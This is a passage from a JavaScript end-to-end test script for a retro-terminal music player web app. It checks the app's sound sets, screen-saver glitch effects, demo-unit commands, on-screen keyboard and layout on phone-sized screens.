    check(fetched.length === 25 && fetched.every((u) => u.startsWith(appUrl + 'sounds/')), 'the list and its 24 clips came from the page\u2019s own folder', fetched.length + ' requests');
    await line('play starman');
    await says('PLAYBACK STARTED.', 'commands run as before with recorded sounds');
    check(await page.js('__dbg.Sound.voice') === 1, 'sound set 1 to begin with');
    await line('voice');
    await says('SOUND SET 2 SELECTED.');
    check(await page.js('__dbg.Sound.voice') === 2, 'VOICE swaps to sound set 2');
    await line('plya');
    await line('voice 1');
    check(await page.js('__dbg.Sound.voice') === 1, 'VOICE 1 swaps back');
    await page.goto(appUrl);
    await wakeUp();
    await line('voice 2');
    await page.goto(appUrl);
    await wakeUp();
    check(await page.js('__dbg.Sound.voice') === 2, 'the chosen sound set is remembered');
    await line('voice 1');
    await line('test');
    await says('TEST COMPLETE.', 'TEST plays every sound without a hitch');
  },

  /* The screen saver: a turning block of 3D pixels with a letter on each side, and a name under it. */
  async saver() {
    config = { sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'dark');
    await page.goto(appUrl);
    await dormant();
    const lit = () => page.js(`(() => { const c = document.getElementById('crt-core'); const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let n = 0, h = 0; for (let i = 3; i < d.length; i += 4 * 53) { if (d[i] > 40) { n++; h = (h * 31 + i) >>> 0; } } return [n, h]; })()`);
    await sleep(500);
    const first = await lit();
    await sleep(700);
    const second = await lit();
    check(first[0] > 300, 'the resting tube shows a picture', String(first[0]));
    check(first[1] !== second[1], 'and the picture is moving');
    for (const [name, angle] of [['L', 0], ['turning', 0.75], ['E', Math.PI / 2], ['back', Math.PI]]) {
      await page.js(`__dbg.Saver.hold = ${angle}`);
      await sleep(450);
      await page.shot(path.join(shots, `saver-${name}.png`));
    }
    /* Waking: the picture tears sideways from the moment of the key press, the terminal's own
       screen arrives through it, and it settles. */
    const strength = () => page.js('__dbg.interferenceNow()');
    check(await strength() === 0, 'at rest the picture is steady');
    await page.js('__dbg.Saver.hold = 0.75; __dbg.glitch(600000)');
    await sleep(350);
    await page.shot(path.join(shots, 'glitch-1-saver-breaking-up.png'));
    await page.js('__dbg.Saver.hold = null; __dbg.glitch(1)');
    await sleep(200);
    await page.key('x');
    await sleep(60);
    const early = await strength();
    check(early > 0.5 && await page.js('__dbg.S.mode') === 'boot', 'a key press tears the picture at once', String(early));
    await page.shot(path.join(shots, 'glitch-2-waking.png'));
    await ready();
    await says('ARCHIVE ....... DEMO UNIT', 'then puts the saver away and wakes the terminal');
    await waitFor(async () => (await strength()) === 0, 'the interference to end');
    /* The text below the status bar, with the cursor put away so that nothing in it changes by itself. */
    const picture = () => page.js(`(() => { const c = document.getElementById('crt-core'); const d = c.getContext('2d').getImageData(0, Math.round(c.height * 0.12), c.width, Math.round(c.height * 0.5)).data; let h = 0, n = 0; for (let i = 3; i < d.length; i += 4 * 7) { h = (h * 31 + d[i]) >>> 0; if (d[i] > 40) n++; } return [h, n]; })()`);
    await page.js('window.__held = __dbg.T.input; __dbg.T.input = null; __dbg.glitch(1)');
    await sleep(800);
    const clean = await picture();
    await page.js('__dbg.glitch(600000)');
    await sleep(300);
    const torn = await picture();
    await page.shot(path.join(shots, 'glitch-3-text-tearing.png'));
    await page.js('__dbg.glitch(1)');
    await sleep(800);
    const after = await picture();
    check(clean[1] > 300 && torn[0] !== clean[0], 'interference moves the text about', clean.join(' ') + ' / ' + torn.join(' '));
    check(after[0] === clean[0], 'and leaves the picture exactly as it was', clean.join(' ') + ' / ' + after.join(' '));
    await page.js('__dbg.T.input = __held; __dbg.glitch(1)');
    await page.shot(path.join(shots, 'glitch-4-settled.png'));
    await line('play starman');
    await page.type('logo');
    await page.key('Enter');
    await waitFor(() => page.js('__dbg.S.mode === "standby"'), 'LOGO to take effect');
    check(await page.js('__dbg.P.playing') === true, 'LOGO shows the saver and leaves the music playing');
    /* Anyone who has asked their device for less motion gets the change of picture without the tearing. */
    await page.send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }, { name: 'prefers-reduced-motion', value: 'reduce' }] });
    await page.goto(appUrl);
    await dormant();
    await page.key('x');
    await sleep(60);
    check(await strength() === 0, 'with less motion asked for, waking does not tear the picture');
    await ready();
    await says('ARCHIVE ....... DEMO UNIT', 'and the terminal wakes all the same');
    await page.view(390, 760, 3, 'dark');
    await page.goto(appUrl);
    await dormant();
    await page.js('__dbg.Saver.hold = 0.75');
    await sleep(500);
    await page.shot(path.join(shots, 'saver-phone.png'), { scale: 2 / 3 });
    const size = await page.js('[document.documentElement.scrollWidth, innerWidth]');
    check(size[0] <= size[1], 'the saver fits a phone-sized screen', size.join(' '));
  },

  /* The demo unit, dark housing: no Spotify at all. */
  async demo() {
    config = { sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'dark');
    await page.goto(appUrl);
    await wakeUp();
    await says('ARCHIVE ....... DEMO UNIT');
    check((await statusBar()).includes('MU/SIC 6000  DEMO'), 'the status bar says it is a demo unit', await statusBar());
    await page.js('for (let i = 0; i < 4; i++) document.getElementById("tube").dispatchEvent(new PointerEvent("pointerup", { bubbles: true, pointerType: "touch" }))');
    check(await page.js('document.getElementById("deck").hidden') && await page.js('document.querySelectorAll("button").length') === 0, 'on the real terminal there is no button, and touching the screen brings up no keyboard');
    const grid = await page.js('[__dbg.T.cols, __dbg.T.rows]');
    check(grid[0] >= 38 && grid[0] <= 42 && grid[1] >= 13, 'full-screen tube gives about 40 columns and plenty of rows', grid.join(' x '));
    await line('help');
    await says(' PLAY     FIND AND PLAY A SONG');
    await says(" ALBUMS   LIST AN ARTIST'S ALBUMS");
    await page.shot(path.join(shots, 'demo-1-help-dark.png'));
    await line('play queen');
    await page.key('ArrowDown');
    await page.key('ArrowDown');
    await page.key('ArrowDown');
    await sleep(350);
    await page.shot(path.join(shots, 'demo-2-list-highlight-dark.png'));
    await page.key('Enter');
    await ready();
    await says('NUMBER> 3', 'the arrow choice is echoed as its number');
    await says('LOADING BOHEMIAN RHAPSODY');
    await says('DEMO UNIT. NO MUSIC IS SENT.');
    await line('queue rocket man');
    await says('NUMBER 1 IN LINE.');
    await line('status');
    await says('NEXT IN LINE: ROCKET MAN');
    /* Albums in the demo archive: an artist's records, then the songs on one. */
    await line('clear');
    await line('albums');
    check(await page.js('__dbg.T.input.prompt') === 'ARTIST> ', 'ALBUMS asks which artist');
    await line('beatles');
    let seen = await transcript();
    check(seen.includes('ALBUMS BY THE BEATLES') && / 1 +ABBEY ROAD +1969/.test(seen) && / 2 +REVOLVER +1966/.test(seen), 'the demo unit lists an artist’s albums', seen);
    await sleep(300);
    await page.shot(path.join(shots, 'demo-3-albums-dark.png'));
    await line('1');
    seen = await transcript();
    check(/ 1 +HERE COMES THE SUN +03:05/.test(seen) && / 2 +OCTOPUS'S GARDEN +02:51/.test(seen), 'and the songs on the one chosen', seen);
    await sleep(300);
    await page.shot(path.join(shots, 'demo-4-album-songs-dark.png'));
    await line('2');
    await says("LOADING OCTOPUS'S GARDEN", 'choosing a song plays the album from there');
    check((await statusBar()).includes("OCTOPUS'S GARDEN"), 'and the status bar shows it', await statusBar());
    await line('albums queen');
    await line('3');
    await says('LOADING A NIGHT AT THE OPERA', 'an album of one song plays without asking which');
    await line('open albums by nobody');
    await says('NO ARTIST FOUND FOR NOBODY.');
    await says('THE DEMO UNIT KNOWS QUEEN AND A FEW MORE.');
    await line('sound off');
    check(await lamp('snd') === 'off' && (await statusBar()).includes('MUTE'), 'SOUND OFF shows MUTE in the status bar', await statusBar());
    await line('sound on');
    check(await lamp('snd') === 'go' && !(await statusBar()).includes('MUTE'), 'SOUND ON clears it', await statusBar());
    await line('help 2');
    await says('MORE COMMANDS');
    await line('link');
    await says('THIS IS A DEMO UNIT.');
    await line('volume 3');
    await page.type('good night');
    await page.key('Enter');
    await waitFor(() => page.js('__dbg.S.mode === "standby"'), 'GOOD NIGHT to take effect');
    check(await page.js('__dbg.S.mode') === 'standby', 'GOOD NIGHT puts it to sleep');
    check(await page.js('__dbg.P.playing') === false, 'and holds the music');
  },

  /* The on-screen keyboard, when asked for, by touch. */
  async screenKeys() {
    config = { screenKeys: true, sleepAfterMinutes: 0 };
    await page.view(1180, 820, 2, 'light', true);
    await page.goto(appUrl);
    await dormant();
    check(!(await page.js('document.getElementById("deck").hidden')), 'screenKeys shows the keyboard deck');
    await page.tap('.key[data-key="P"]');
    await ready();
    for (const k of ['H', 'E', 'L', 'P', 'ENTER']) await page.tap(`.key[data-key="${k}"]`);
    await ready();
    await says('COMMANDS', 'the deck types by touch');
    await page.shot(path.join(shots, 'keys-1-deck.png'));
  },

  /* The single-file demo page, wrapped the way its host wraps it. */
  async demoPage() {
    const skeleton = '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover"><style>:root{color-scheme:light;padding:env(safe-area-inset-top,0px) 0 env(safe-area-inset-bottom,0px)}body{margin:0;font:14px system-ui,sans-serif}img{max-width:100%}[hidden]{display:none!important}</style></head><body>';
    fs.mkdirSync(path.join(root, 'dist'), { recursive: true });
    fs.writeFileSync(path.join(root, 'dist', 'preview.html'), skeleton + buildDemoPage({ debug: true }) + '</body></html>');
    /* The packed page expects the sounds folder beside it, as it will be when published. */
    fs.mkdirSync(path.join(root, 'dist', 'sounds'), { recursive: true });
    for (const f of fs.readdirSync(path.join(root, 'sounds'))) {
      if (/\.(wav|json)$/.test(f)) fs.copyFileSync(path.join(root, 'sounds', f), path.join(root, 'dist', 'sounds', f));
    }
    await page.view(1024, 700, 2, 'light');
    await page.goto(appUrl + 'dist/preview.html');
    await wakeUp();
    await says('ARCHIVE ....... DEMO UNIT', 'the packed page boots as a demo unit');
    await page.js('__dbg.Sound.settle()', true);
    check(await page.js('__dbg.Sound.pack.sounds.length') === 15, 'and plays the recordings published beside it');
    await line('play starman');
    await says('PLAYBACK STARTED.');
    const tripleTap = 'for (let i = 0; i < 3; i++) document.getElementById("tube").dispatchEvent(new PointerEvent("pointerup", { bubbles: true }))';
    check(await page.js('document.querySelectorAll("button").length') === 0, 'the packed page draws no button on the screen');
    check(await page.js('document.getElementById("deck").hidden'), 'and the keyboard is hidden to begin with');
    await page.js('document.getElementById("tube").dispatchEvent(new PointerEvent("pointerup", { bubbles: true, pointerType: "mouse" }))');
    check(await page.js('document.getElementById("deck").hidden'), 'a click with a mouse leaves it hidden');
    await sleep(800);
    await page.js('document.getElementById("tube").dispatchEvent(new PointerEvent("pointerup", { bubbles: true, pointerType: "touch" }))');
    await sleep(400);
    check(!(await page.js('document.getElementById("deck").hidden')) && await page.js('document.querySelectorAll(".key").length') === 40, 'the touch of a finger brings up the on-screen keyboard');
    await sleep(800);
    await page.js(tripleTap);
    await sleep(400);
    check(await page.js('document.getElementById("deck").hidden'), 'three quick taps put it away');
    await sleep(800);
    await page.js(tripleTap);
    await sleep(400);
    check(!(await page.js('document.getElementById("deck").hidden')), 'and three more bring it back');
    const size = await page.js('[document.documentElement.scrollWidth, innerWidth, document.documentElement.scrollHeight, innerHeight]');
    check(size[0] <= size[1] && size[2] <= size[3], 'and it still fits the frame', size.join(' '));
    await page.shot(path.join(shots, 'page-1-with-keys.png'));
    await sleep(800);
    await page.js(tripleTap);
    await sleep(400);
    await page.shot(path.join(shots, 'page-2-keyboard-only.png'));
    await page.view(390, 700, 3, 'dark');
    await page.goto(appUrl + 'dist/preview.html');
    await wakeUp();
    const small = await page.js('[document.documentElement.scrollWidth, innerWidth]');
    check(small[0] <= small[1], 'the packed page fits a phone width', small.join(' '));
  },

  /* Small screens: nothing may spill sideways. */
  async small() {
    config = { sleepAfterMinutes: 0 };
    await page.view(390, 760, 3, 'light');
    await page.goto(appUrl);
    await wakeUp();
    await line('play queen');
    const size = await page.js('[document.documentElement.scrollWidth, innerWidth, document.documentElement.scrollHeight, innerHeight]');
    check(size[0] <= size[1] && size[2] <= size[3], 'nothing spills past a phone-sized screen', size.join(' '));
    await page.shot(path.join(shots, 'small-1-phone.png'), { scale: 2 / 3 });
    await line('1');
    await line('albums beatles');
    await line('1');
    const seen = await transcript();
    check(/ 1 +ABBEY ROAD/.test(seen) && / 2 +OCTOPUS'S GARDEN/.test(seen), 'albums and their songs are listed on a phone-sized screen', seen);
    const after = await page.js('[document.documentElement.scrollWidth, innerWidth, document.documentElement.scrollHeight, innerHeight]');
    check(after[0] <= after[1] && after[2] <= after[3], 'and still nothing spills', after.join(' '));
    await page.shot(path.join(shots, 'small-2-phone-album.png'), { scale: 2 / 3 });
  },
};

const wanted = process.argv.slice(2);
let crashed = null;
try {
  for (const name of (wanted.length ? wanted : Object.keys(scenarios))) {
    if (!scenarios[name]) throw new Error('unknown scenario: ' + name);
    console.log('\n' + name);
    await scenarios[name]();
  }
} catch (err) {
  crashed = err;
  console.log('\n  CRASH ' + err.message);
  try { console.log('  screen:\n' + (await transcript())); await page.shot(path.join(shots, 'zz-crash.png')); } catch { /* no page to look at */ }
}
/* The browser logs every 401 as an error, including the one the expired-token check provokes on purpose. */
const pageErrors = [...new Set(page.errors)].filter((e) => !/status of 401/.test(e) && !/favicon\.ico/.test(e));
await page.close();
await app.close();
await mock.close();

const failed = results.filter((r) => !r.ok);
console.log('\n' + (results.length - failed.length) + ' of ' + results.length + ' checks passed'
  + (pageErrors.length ? '\npage errors:\n  ' + pageErrors.join('\n  ') : '\nno page errors'));
process.exit(crashed || failed.length || pageErrors.length ? 1 : 0);
